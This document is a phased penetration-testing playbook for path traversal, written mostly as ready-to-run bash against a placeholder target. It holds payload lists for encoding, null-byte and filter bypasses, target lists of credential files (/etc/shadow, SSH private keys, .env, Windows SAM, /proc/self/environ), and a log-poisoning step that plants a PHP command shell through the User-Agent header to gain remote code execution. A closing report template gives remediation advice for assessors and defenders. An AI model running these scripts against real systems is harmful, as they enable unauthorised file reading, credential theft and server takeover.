# Advanced Path / Directory Traversal

## Overview
Path traversal (directory traversal) vulnerabilities allow attackers to read, and sometimes write, arbitrary files on the server by manipulating file path parameters. Advanced exploitation goes beyond simple `../` sequences to include encoding bypasses, null byte injection, OS-specific path tricks, and filter evasion chains. Successful exploitation can lead to source code disclosure, configuration file leakage (database credentials, API keys), and in some cases remote code execution via log poisoning or file upload chain. This playbook covers comprehensive techniques across multiple operating systems and web frameworks.

## Prerequisites

```bash
# Tools and setup needed
curl --version
ffuf -V
nuclei -version
httpx -version
python3 --version
wfuzz --version 2>/dev/null || pip install wfuzz
```

---

## Phase 1: Identify File Inclusion / Path Parameters

```bash
# Discover parameters that reference files

# Common parameter names for file operations
PARAMS=("file" "path" "page" "doc" "document" "folder" "root" "template"
        "include" "dir" "lang" "language" "pdf" "design" "filename"
        "content" "filepath" "resource" "download" "view" "attachment"
        "img" "image" "style" "css" "log" "config" "module" "action"
        "src" "source" "load" "read" "url" "data" "input" "output")

# Test each parameter on the main page
for param in "${PARAMS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET/?${param}=test.txt")
  if [ "$STATUS" != "404" ] && [ "$STATUS" != "000" ]; then
    echo "Potential file param: $param (HTTP $STATUS)" | tee -a /workspace/output/TARGET_traversal_params.txt
  fi
done

# Check for file download endpoints
curl -s "https://TARGET/" | grep -oE 'href="[^"]*\?(file|path|doc|download|attachment)=[^"]*"' | \
  sort -u | tee -a /workspace/output/TARGET_traversal_params.txt

# Fuzz for file-handling endpoints
ffuf -u "https://TARGET/FUZZ" \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt \
  -mc 200 \
  -o /workspace/output/TARGET_traversal_endpoints.json

# Check for common vulnerable endpoint patterns
for endpoint in /download /readfile /fetch /include /template /export /view; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET${endpoint}?file=test")
  echo "$endpoint -> $STATUS" | tee -a /workspace/output/TARGET_traversal_params.txt
done
```

---

## Phase 2: Basic Path Traversal (../ Sequences)

```bash
# Standard directory traversal attempts against identified parameters

# Linux /etc/passwd as proof of concept
TRAVERSALS=(
  "../../../etc/passwd"
  "../../../../etc/passwd"
  "../../../../../etc/passwd"
  "../../../../../../etc/passwd"
  "../../../../../../../etc/passwd"
  "../../../../../../../../etc/passwd"
  "../../../../../../../../../etc/passwd"
  "../../../../../../../../../../etc/passwd"
)

for trav in "${TRAVERSALS[@]}"; do
  RESP=$(curl -s "https://TARGET/?file=${trav}")
  if echo "$RESP" | grep -q "root:"; then
    echo "VULNERABLE with: $trav" | tee -a /workspace/output/TARGET_traversal_basic.txt
    echo "$RESP" | head -5 | tee -a /workspace/output/TARGET_traversal_basic.txt
    break
  fi
done

# Windows targets
WIN_FILES=(
  "..\\..\\..\\..\\windows\\win.ini"
  "../../../../windows/win.ini"
  "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts"
  "../../../../windows/system32/drivers/etc/hosts"
  "../../../../boot.ini"
)

for trav in "${WIN_FILES[@]}"; do
  RESP=$(curl -s "https://TARGET/?file=${trav}")
  if echo "$RESP" | grep -qi "fonts\|extensions\|localhost"; then
    echo "WINDOWS TRAVERSAL with: $trav" | tee -a /workspace/output/TARGET_traversal_basic.txt
    echo "$RESP" | head -5 | tee -a /workspace/output/TARGET_traversal_basic.txt
  fi
done

# Absolute path test (no traversal needed, just supply full path)
curl -s "https://TARGET/?file=/etc/passwd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_basic.txt
curl -s "https://TARGET/?file=C:\\windows\\win.ini" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_basic.txt
```

---

## Phase 3: Encoding Bypass Techniques

```bash
# When basic ../ is filtered, use encoding to bypass

# URL encoding of ../
curl -s "https://TARGET/?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd" | head -5 | \
  tee /workspace/output/TARGET_traversal_encoding.txt

# Double URL encoding (../ = %252e%252e%252f)
curl -s "https://TARGET/?file=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_encoding.txt

# Unicode / UTF-8 encoding
curl -s "https://TARGET/?file=..%c0%af..%c0%af..%c0%afetc/passwd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_encoding.txt

# Overlong UTF-8 encoding
curl -s "https://TARGET/?file=..%c0%2f..%c0%2f..%c0%2fetc/passwd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_encoding.txt

curl -s "https://TARGET/?file=%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_encoding.txt

# Backslash encoding (Windows and some parsers)
curl -s "https://TARGET/?file=..%5c..%5c..%5cetc%5cpasswd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_encoding.txt

# 16-bit Unicode encoding
curl -s "https://TARGET/?file=..%u2216..%u2216..%u2216etc/passwd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_encoding.txt

# Mixed encoding
curl -s "https://TARGET/?file=..%252f..%2f..%c0%afetc/passwd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_encoding.txt

# URL encoding the entire path
curl -s "https://TARGET/?file=%2F%65%74%63%2F%70%61%73%73%77%64" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_encoding.txt

# HTML entity encoding (if processed by HTML parser first)
curl -s "https://TARGET/?file=..&#47;..&#47;..&#47;etc&#47;passwd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_encoding.txt
```

---

## Phase 4: Null Byte & Extension Bypass

```bash
# Null byte injection terminates the string in C-based functions
# Bypasses extension checks: require(".php") -> "../../../etc/passwd%00.php"

# Null byte injection (works on older PHP < 5.3.4, some Java, etc.)
curl -s "https://TARGET/?file=../../../etc/passwd%00" | head -5 | \
  tee /workspace/output/TARGET_traversal_null.txt

curl -s "https://TARGET/?file=../../../etc/passwd%00.php" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_null.txt

curl -s "https://TARGET/?file=../../../etc/passwd%00.html" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_null.txt

curl -s "https://TARGET/?file=../../../etc/passwd%00.jpg" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_null.txt

# Extension bypass without null byte
# Truncation via very long path
python3 -c "print('../' * 2048 + 'etc/passwd')" | xargs -I {} curl -s "https://TARGET/?file={}" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_null.txt

# Dot truncation (Windows — ignore trailing dots)
curl -s "https://TARGET/?file=../../../etc/passwd....." | head -5 | \
  tee -a /workspace/output/TARGET_traversal_null.txt

# Semicolon extension bypass (IIS)
curl -s "https://TARGET/?file=../../../etc/passwd;.jpg" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_null.txt

# Double extension bypass
curl -s "https://TARGET/?file=../../../etc/passwd.jpg.bak" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_null.txt

# Extra slashes and dots
curl -s "https://TARGET/?file=....//....//....//etc/passwd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_null.txt

curl -s "https://TARGET/?file=..../..../..../etc/passwd" | head -5 | \
  tee -a /workspace/output/TARGET_traversal_null.txt
```

---

## Phase 5: OS-Specific & Framework-Specific Targets

```bash
# High-value files to exfiltrate per operating system

# Linux target files
LINUX_FILES=(
  "/etc/passwd"
  "/etc/shadow"
  "/etc/hosts"
  "/etc/hostname"
  "/etc/issue"
  "/proc/self/environ"
  "/proc/self/cmdline"
  "/proc/version"
  "/proc/self/fd/0"
  "/var/log/apache2/access.log"
  "/var/log/apache2/error.log"
  "/var/log/nginx/access.log"
  "/var/log/auth.log"
  "/home/*/.ssh/id_rsa"
  "/home/*/.bash_history"
  "/root/.bash_history"
  "/root/.ssh/id_rsa"
  "/etc/apache2/apache2.conf"
  "/etc/nginx/nginx.conf"
  "/etc/mysql/my.cnf"
)

for target_file in "${LINUX_FILES[@]}"; do
  RESP=$(curl -s "https://TARGET/?file=../../../../../../..${target_file}")
  SIZE=$(echo "$RESP" | wc -c)
  if [ "$SIZE" -gt 50 ]; then
    echo "READABLE ($SIZE bytes): $target_file" | tee -a /workspace/output/TARGET_traversal_files.txt
    echo "$RESP" | head -3 >> /workspace/output/TARGET_traversal_files.txt
    echo "---" >> /workspace/output/TARGET_traversal_files.txt
  fi
done

# Windows target files
WIN_TARGETS=(
  "C:\\windows\\win.ini"
  "C:\\windows\\system32\\drivers\\etc\\hosts"
  "C:\\windows\\system32\\config\\sam"
  "C:\\inetpub\\wwwroot\\web.config"
  "C:\\windows\\repair\\sam"
  "C:\\windows\\debug\\netsetup.log"
  "C:\\boot.ini"
  "C:\\windows\\system.ini"
  "C:\\users\\administrator\\.ssh\\id_rsa"
  "C:\\xampp\\apache\\conf\\httpd.conf"
  "C:\\xampp\\mysql\\bin\\my.ini"
)

for target_file in "${WIN_TARGETS[@]}"; do
  RESP=$(curl -s "https://TARGET/?file=${target_file}")
  SIZE=$(echo "$RESP" | wc -c)
  if [ "$SIZE" -gt 50 ]; then
    echo "WIN READABLE ($SIZE bytes): $target_file" | tee -a /workspace/output/TARGET_traversal_files.txt
  fi
done

# Framework-specific configuration files
FRAMEWORK_FILES=(
  "../../.env"
  "../../config/database.yml"
  "../../wp-config.php"
  "../../config.php"
  "../../settings.py"
  "../../application.properties"
  "../../application.yml"
  "../../web.xml"
  "../../.git/config"
  "../../.git/HEAD"
  "../../package.json"
  "../../composer.json"
  "../../Gemfile"
)

for target_file in "${FRAMEWORK_FILES[@]}"; do
  RESP=$(curl -s "https://TARGET/?file=${target_file}")
  SIZE=$(echo "$RESP" | wc -c)
  if [ "$SIZE" -gt 50 ]; then
    echo "FRAMEWORK FILE ($SIZE bytes): $target_file" | tee -a /workspace/output/TARGET_traversal_files.txt
    echo "$RESP" | head -5 >> /workspace/output/TARGET_traversal_files.txt
  fi
done

# /proc/self/environ — may contain environment variables with secrets
curl -s "https://TARGET/?file=../../../../../proc/self/environ" | \
  tr '\0' '\n' | tee /workspace/output/TARGET_traversal_environ.txt
```

---

## Phase 6: Filter Bypass Chains & Advanced Techniques

```bash
# Comprehensive filter bypass combinations

# Create a complete bypass payload list
cat > /tmp/traversal_payloads.txt << 'EOF'
../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
..%c0%af..%c0%af..%c0%afetc/passwd
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd
....//....//....//etc/passwd
..../..../..../etc/passwd
..;/..;/..;/etc/passwd
..%00/..%00/..%00/etc/passwd
..%0d/..%0d/..%0d/etc/passwd
..%5c..%5c..%5cetc/passwd
..\/..\/..\/etc/passwd
/.....\\.....\\etc/passwd
..\\..\\..\\/etc/passwd
/etc/passwd
//etc//passwd
/./etc/./passwd
/etc/passwd%00.png
/etc/passwd%0a.png
....//....//....//....//etc/passwd
..4%2f..4%2f..4%2fetc/passwd
%uff0e%uff0e%u2215%uff0e%uff0e%u2215etc%u2215passwd
EOF

# Fuzz with all payloads
while read payload; do
  RESP=$(curl -s "https://TARGET/?file=${payload}")
  if echo "$RESP" | grep -q "root:"; then
    echo "BYPASS SUCCESS: $payload" | tee -a /workspace/output/TARGET_traversal_bypasses.txt
  fi
done < /tmp/traversal_payloads.txt

# ffuf-based comprehensive fuzzing
ffuf -u "https://TARGET/?file=FUZZ" \
  -w /tmp/traversal_payloads.txt \
  -mr "root:" \
  -o /workspace/output/TARGET_traversal_ffuf.json

# POST-based traversal (some apps only accept file via POST)
while read payload; do
  RESP=$(curl -s -X POST "https://TARGET/download" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "file=${payload}")
  if echo "$RESP" | grep -q "root:"; then
    echo "POST BYPASS: $payload" | tee -a /workspace/output/TARGET_traversal_bypasses.txt
  fi
done < /tmp/traversal_payloads.txt

# JSON body path traversal
curl -s -X POST "https://TARGET/api/read" \
  -H "Content-Type: application/json" \
  -d '{"filepath":"../../../etc/passwd"}' | head -5 | \
  tee -a /workspace/output/TARGET_traversal_bypasses.txt

# Nuclei path traversal templates
nuclei -u "https://TARGET" \
  -t /root/nuclei-templates/http/vulnerabilities/generic/generic-linux-lfi.yaml \
  -t /root/nuclei-templates/http/vulnerabilities/generic/generic-windows-lfi.yaml \
  -o /workspace/output/TARGET_nuclei_traversal.txt

# Log poisoning (LFI to RCE via injecting PHP into logs)
# Step 1: Inject PHP code into access log via User-Agent
curl -s "https://TARGET/" \
  -H "User-Agent: <?php system(\$_GET['cmd']); ?>"

# Step 2: Include the access log file
curl -s "https://TARGET/?file=../../../../../var/log/apache2/access.log&cmd=id" | \
  grep -i "uid=" | tee /workspace/output/TARGET_traversal_rce.txt

# /proc/self/fd symlink traversal
for fd in $(seq 0 20); do
  RESP=$(curl -s "https://TARGET/?file=../../../../../proc/self/fd/$fd")
  SIZE=$(echo "$RESP" | wc -c)
  if [ "$SIZE" -gt 50 ]; then
    echo "FD $fd readable ($SIZE bytes)" | tee -a /workspace/output/TARGET_traversal_proc.txt
  fi
done

echo "=== Summary ===" > /workspace/output/TARGET_traversal_summary.txt
cat /workspace/output/TARGET_traversal_basic.txt 2>/dev/null >> /workspace/output/TARGET_traversal_summary.txt
cat /workspace/output/TARGET_traversal_bypasses.txt 2>/dev/null >> /workspace/output/TARGET_traversal_summary.txt
echo "Files read:" >> /workspace/output/TARGET_traversal_summary.txt
cat /workspace/output/TARGET_traversal_files.txt 2>/dev/null >> /workspace/output/TARGET_traversal_summary.txt
cat /workspace/output/TARGET_traversal_summary.txt
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: Path Traversal / Directory Traversal
Severity: High (file read) / Critical (RCE via log poisoning)
Affected Parameter: <parameter name>
Affected Endpoint: <URL>
Bypass Method: <encoding type / null byte / filter evasion>
Files Accessed:
  - /etc/passwd
  - /etc/shadow (if readable)
  - Application configuration files
  - Environment variables (/proc/self/environ)
Evidence:
  - /workspace/output/TARGET_traversal_basic.txt (basic traversal proof)
  - /workspace/output/TARGET_traversal_encoding.txt (encoding bypass results)
  - /workspace/output/TARGET_traversal_files.txt (exfiltrated file contents)
  - /workspace/output/TARGET_traversal_bypasses.txt (successful bypass methods)
  - /workspace/output/TARGET_traversal_rce.txt (RCE via log poisoning, if achieved)
Impact:
  - Read arbitrary files including source code and configuration
  - Exfiltrate credentials (database, SSH keys, API keys)
  - Potential RCE via log poisoning or file upload chains
  - Information disclosure of server internals
Remediation:
  - Use a file ID or allowlist instead of user-supplied file paths
  - Canonicalize the path and verify it stays within the intended directory
  - Reject path separators (/, \, ..) in user input entirely
  - Run the application with minimal filesystem permissions
  - Disable directory listing and restrict log file permissions
  - Use chroot or containerization to limit filesystem access scope
```
